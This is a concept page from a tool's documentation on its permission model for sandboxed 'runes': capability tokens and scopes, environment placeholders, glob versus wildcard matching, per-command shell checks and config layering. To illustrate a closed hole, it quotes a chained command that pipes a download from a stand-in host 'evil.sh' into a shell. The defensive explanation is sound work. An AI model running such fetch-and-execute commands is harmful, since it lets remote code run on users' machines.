---
type: concept
title: Permission
description: A capability a rune may exercise, written as a token and a pattern, granted per lifecycle in configuration and checked at every call rather than assumed.
tags: [concept, permission, security]
---

# Permission

A permission is a string: a capability token, then a scope the token applies to.

```
fs.read:./src/**
shell.run:git *
http.fetch:GET::**/q/health
cache.write:@local-cache::qdev-server
```

Grants live in configuration — a project's `.crunes/config.json`, or a plugin's manifest — never in the rune. A rune cannot grant itself anything, and reading the rune tells you what it *attempts*, not what it *may*.

## Granted per lifecycle block, never flat

Grants nest under the block they apply to:

```json
{
  "run": {
    "command": "src/index.rune.js",
    "permissions": { "allow": ["fs.read:./src/**"] }
  }
}
```

A flat `{ "allow": [...] }` or legacy `permissions.run` is rejected at config load. `run` and `repl` are separate blocks and neither inherits from the other. Script runes (`.sh`, `.py`, `.js`, programs on PATH) run natively outside the sandbox and do not accept permissions blocks.

## Values from the environment and from vars

A rule may hold placeholders, filled in when the rune is about to run:

| Written | Filled with |
|---|---|
| `${env:NAME}` | the environment variable |
| `${env:NAME:-default}` | the variable, or the default when it is missing or empty |
| `${vars:name}` | the rune's var; a list gives one rule per entry |

```json
"vars": { "roots": ["docs/knowledge-bases", "engine/docs/knowledge-bases"] },
"run": { "permissions": { "allow": ["fs.read:${vars:roots}/**", "fs.read:${env:CLAUDE_CONFIG_DIR}/projects/**"] } }
```

**A missing value never becomes an empty one**, because `fs.read:${env:X}/**` would then read as `fs.read:/**`. An `allow` rule that needs a missing variable grants nothing, and `crunes doctor` names it. A `deny` rule that needs one stops the rune, since dropping it would permit what it was written to refuse.

**An environment value is text, not a pattern.** One holding `*`, brackets or another pattern character is refused in a rule, directly or through a var, so the environment cannot widen a grant. A var's own value may hold a pattern: whoever writes the config could write the rule.

**Only the process environment is read**, never a `.env` file. A rune reaches those through `env.read`.

`key-` entries are compared before anything is filled in, so a plugin's rule is removed by writing it as the plugin does. `$${` writes a literal `${`. The same placeholders work in a rune's `vars`, except that a var cannot use another var, and in `run.argv`; see [Rune configuration](/specs/rune-config.md).

A plugin's manifest may not read the environment in its default `vars`. A rune reads vars without a grant, so the value would reach the plugin without the `env.read` the user is asked to approve.

## Unrestricted access

When a sandboxed isolate rune needs broad host capabilities without micro-grants, `"allow": ["*"]` (or `"*:*"`) authorises all capabilities (`fs.*`, `shell.*`, `http.*`, `ws.*`, `env.read`, `sqlite.*`, `cache.*`, `notify.send`). Explicit rules in `deny` still take precedence and are strictly checked first, allowing patterns like `"allow": ["*"], "deny": ["fs.write:.env*"]`. Plugin consent screens highlight `*` as unrestricted access at install time.

## The matcher depends on what is being matched

Two matchers exist, and which one applies is a property of the capability rather than of the pattern.

**Path-shaped values use glob semantics**, where `*` stops at a `/`. This covers `fs.*`, `http.*` and `ws.*`, because a path or URL segment boundary is a real security boundary: `fs.read:./src/*` should not reach `./src/secrets/key.pem`.

**Flat values use wildcard semantics**, where `*` matches anything including slashes, spaces and commas. This covers shell commands, rune keys, env var names and store names, because those have no segment structure — `shell.run:bash *` has to match `bash ./run.sh --profile=dev,staging`, and a path-aware matcher would silently refuse it.

## Shell grants are checked per command position

A shell grant authorises **one command in one position**, not a command line. `git log | head -20` needs both `shell.run:git *` and `shell.run:head *`, because each command in a pipeline, sequence, subshell or substitution is checked independently.

This closed a real hole: `shell.run:git *` matched against the whole line once authorised `git log && curl evil.sh | sh`. Redirect targets are checked too, as filesystem grants rather than shell ones — `> out.txt` needs `fs.write:out.txt`.

Commands that cannot be decomposed into positions are refused outright, and no grant overrides that: `eval`, `sh -c`, `xargs`, `find -exec`, a variable in command position, heredocs, process substitution and shell control structures. A construct that cannot be classified cannot be checked, and permitting it would make every other grant on the line advisory.

`crunes shell explain '<cmd>'` prints the positions, grants and redirect targets a command resolves to, which is the intended first move on a denial.

## Layering

Grants come from several places and combine by a fixed rule:

* **A plugin declares** what its runes need, and the user consents at install.
* **Each config layer may replace or extend** what lies beneath it, separately for `allow` and for `deny`. Layers apply in order: plugin, global, project, local.
* **A list a layer does not mention is inherited.** Setting only `allow` leaves every inherited `deny` in force.
* **Some grants are automatic.** A plugin rune always gets read access to its own installation directory, and never gets project access without asking.

### Replacing and extending

| Written | Effect on the inherited list |
|---|---|
| `"allow": [...]` | replaced |
| `"allow+": [...]` | these entries are added |
| `"allow-": [...]` | these entries are removed, before anything is added |

```json
"runes": {
  "crunes@session:session": {
    "run": {
      "permissions": {
        "allow+": ["fs.read:~/sandboxes/**"],
        "allow-": ["/gemini/"]
      }
    }
  }
}
```

An entry to remove is compared exactly as written, or as a regular expression when it stands between slashes: `/gemini/`, or `/gemini/i` to ignore case. A regular expression matches anywhere in the entry unless anchored. `deny` and every entry in a rune's `vars` take the same two suffixes. A plain key and its suffixed form in one file are refused, because they contradict each other.

**A plain `allow` on a plugin rune drops the plugin's own grants**, including any a later version of the plugin adds. That is the way to restrict a plugin to an exact list. To grant one thing more, write `allow+`, which is what `crunes permissions allow` does; `crunes doctor` reports a plain list that hides grants.

**A plain `deny` drops inherited denies too.** Write `deny+` to add one.

**`allow-` is not a deny.** It takes an entry off the list, and a broader grant still on the list may allow the same thing. `deny` refuses whatever else is granted.
